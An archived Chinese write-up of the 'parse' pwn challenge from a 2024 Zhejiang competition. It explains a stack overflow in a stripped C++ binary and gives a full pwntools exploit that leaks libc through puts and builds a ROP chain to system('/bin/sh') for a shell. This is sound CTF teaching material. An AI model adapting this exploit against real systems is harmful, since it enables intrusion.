---
title: 2024浙江通信行业职业技能竞赛 - parse
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2024/08/05/parse
published_at: '2024-08-05'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- ROP
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:9a0456b79872aa98260af9b635a6f5d120a47f7ac0a6e5d9a0be58ea9f2005fb
---

> **原文标题**：2024浙江通信行业职业技能竞赛 - parse
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2024/08/05/parse>
> **发布日期**：2024-08-05 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

题目可以在[Releases](https://github.com/RocketMaDev/CTFWriteup/releases/download/career/career.tar.zst)附件中找到

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | amd64 |
| RELRO | Partial |
| Canary | off |
| NX | on |
| PIE | off |
| strip | yes |
| libc | 2.31-0ubuntu9.16 |

## 解题思路

剥了符号的C++题，程序通过`getline`来获取输入，可以输入`\0`字符；
之后程序把输入的字符串复制到栈上，开头有一个签名，然后跟一个包的大小，
可以写为0，这样在构建包对象时`size`就会变成字符串的大小+0x20，可以超过0xff

当输入的长度为0x216时会覆盖到栈上的一个标志，之后可以利用栈溢出

```iseeu
void copyToBuf(Packet *packet,void *src)
{
    undefined buf [256];

    std::__cxx11::basic_string<>::c_str(&packet->content);
    memcpy(buf,src,(ulong)(uint)packet->size);
    return;
}
```

设置标志后就会执行上面的函数，然后打rop回到`main`函数再来一次栈溢出就可以

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']
GOLD_TEXT = lambda x: f'\x1b[33m{x}\x1b[0m'
EXE = './parse'

def payload(lo:int):
    global sh
    if lo:
        sh = process(EXE)
        if lo & 2:
            gdb.attach(sh)
        libc = ELF('/usr/lib/libc.so.6')
    else:
        sh = remote('10.10.26.199', 27370)
        libc = ELF('./libc-2.31.so')
    elf = ELF(EXE)
    gadgets = ROP(elf)
    rdi = gadgets.rdi.address
    ret = gadgets.ret.address
    main = 0x4014e1

    def mkPacket(rop: bytes) -> bytes:
        head = p32(0x12345678) + p32(0)
        return (head + b'0'*0x108 + rop).ljust(0x200) + b'0'*16

    sh.sendline(mkPacket(p64(rdi) + p64(elf.got['puts']) + p64(elf.plt['puts']) + p64(main)))

    sh.recvuntil(b'....\n')
    libcBase = u64(sh.recv(6) + b'\0\0') - libc.symbols['puts']
    success(GOLD_TEXT(f'Leak libcBase: {libcBase:#x}'))
    libc.address = libcBase

    sh.sendline(mkPacket(p64(rdi) + p64(next(libc.search(b'/bin/sh'))) +
                         p64(ret) + p64(libc.symbols['system'])))

    sh.clean()
    sh.interactive()
```

> 环境给了个静态flag，结果显示提交错误，最后换成了动态flag才成
